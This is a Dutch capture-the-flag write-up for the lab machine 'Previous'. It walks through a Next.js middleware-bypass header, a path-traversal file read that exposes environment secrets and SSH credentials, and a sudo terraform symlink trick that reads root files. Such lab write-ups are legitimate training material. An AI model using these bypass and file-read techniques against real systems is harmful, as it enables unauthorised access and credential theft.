#import "/template.typ": article

#document(
  "/writeups/previous.html",
  title: "Previous",
  date: datetime(year: 2025, month: 8, day: 31),
  keywords: ("linux", "medium"),
)[
  #show: article

  Op het eerste gezicht kudo's voor de JS satire. Zo te zien draait hier next en
  deze had een relatief recente CVE waarbij het mogelijk was om alle middleware
  checks over te slaan te met een specifieke header.

  Het gaat dan om:

  ```
  x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
  ```

  Burp zo ingesteld dat dit standaard wordt meegegeven met alle requests en nu
  kan ik voorbij elke inlog of auth check.

  Als een sidenote, op de hoofdpagina van de site is ook het volgende mailadres
  te vinden: `jeremy@previous.htb`. Mogelijk dat dit een user op de box is of
  een username voor een credential.

  = LFI

  Op de _examples_ pagina zit een download link waarmee het voorbeeld te
  downloaden is met een url als:

  ```
  GET /api/download?example=example.ts
  ```

  Kijkend of hier mogelijk een LFI inzit en dat is het geval. Wanneer ik
  enumereer op de verschillende `/proc/` bestanden kom ik het volgende tegen:

  ```env
  # /proc/self/environ matched ook /proc/1/environ dus we zijn docker
  NODE_VERSION=18.20.8
  HOSTNAME=0.0.0.0
  YARN_VERSION=1.22.22
  SHLVL=1
  PORT=3000
  HOME=/home/nextjs
  PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
  NEXT_TELEMETRY_DISABLED=1
  PWD=/app
  NODE_ENV=production
  ```

  ``` ../../.env
  NEXTAUTH_SECRET=82a464f1c3509a81d5c973c31a23c61a
  ```

  #quote[
    Observatie, folders geven een 500 error ipv 404. Dit kunnen we gebruiken met
    een wordlist.
  ]

  = De JS satire is terecht

  NextJS heeft een behoorlijk uitgebreide folder structuur waar veel bestanden
  ook beginnen met `_`. Uiteindelijk door lokaal `nextjs` te draaien heb ik naar
  de build output kunnen kijken. Daar zie ik ook een `manifest.json` en daar
  staat ook in waar verschillende bestanden te vinden zijn. Deze ophalen met de
  LFI geeft een beter beeld.

  ```
  # ../../.next/server/pages-manifest.json
  {
    "/_app": "pages/_app.js",
    "/_error": "pages/_error.js",
    "/api/auth/[...nextauth]": "pages/api/auth/[...nextauth].js",
    "/api/download": "pages/api/download.js",
    "/docs/[section]": "pages/docs/[section].html",
    "/docs/components/layout": "pages/docs/components/layout.html",
    "/docs/components/sidebar": "pages/docs/components/sidebar.html",
    "/docs/content/examples": "pages/docs/content/examples.html",
    "/docs/content/getting-started": "pages/docs/content/getting-started.html",
    "/docs": "pages/docs.html",
    "/": "pages/index.html",
    "/signin": "pages/signin.html",
    "/_document": "pages/_document.js",
    "/404": "pages/404.html"
  }
  ```

  Wanneer ik `nextauth.js` ophaal vind ik in de code credentials voor Jeremy

  ```
  jeremy:MyNameIsJeremyAndILovePancakes
  ```

  Deze credentials werken ook voor SSH en hiermee de user flag te pakken.

  = Privesc

  Jeremy mag met sudo terraform uitvoeren en zo te zien wordt er dan een bestand
  gelezen uit `/root` en weggeschreven in een door Jeremy leesbare locatie. Dit
  moet wel te misbruiken zijn.

  Zo te zien gebruikt dit een terraform variable en deze zijn ook te zetten via
  environment variables. Hiermee is dan de `source_path` te overschrijven naar
  een eigen locatie. Echter hier zit wel wat validatie op.

  - Er moet `/root/examples/` in het pad staan
  - Er mag geen `..` in voor komen

  Dus de truc is om een symlink hiervoor te gebruiken.

  ```bash
  cd /tmp/fff/root/examples/
  ln -s /root/root.txt
  ```

  Nu kunnen we met het volgende terraform runnen en dan schrijven we root
  bestanden leesbaar weg

  ```bash
  export TF_VAR_source_path="/tmp/fff/root/examples/root.txt"
  sudo terraform -chdir=/opt/examples apply
  ```
]
